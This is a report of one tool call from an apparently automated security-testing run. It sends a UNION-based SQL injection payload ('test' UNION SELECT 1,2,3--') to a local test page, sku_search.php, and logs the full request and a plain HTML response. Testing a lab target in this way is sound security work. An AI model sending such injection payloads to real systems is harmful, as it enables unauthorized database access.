# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: test_sqli_union_select_raw
- **Call ID**: 3EyLF67uIEkgxsq7CqWbqxVSm5W

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: search=test' UNION SELECT 1,2,3--
content-type: application/x-www-form-urlencoded
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (286 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 33

search=test' UNION SELECT 1,2,3--
[info] remote 127.0.0.1:8081 is open
[info] dns: 196ns, connect: 155.46µs, server: 17.827879ms, total: 18.293728ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:286] saved to /home/djx/yakit-projects/temp/http-request-1494816606.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-3615365627.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 02:42:35 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
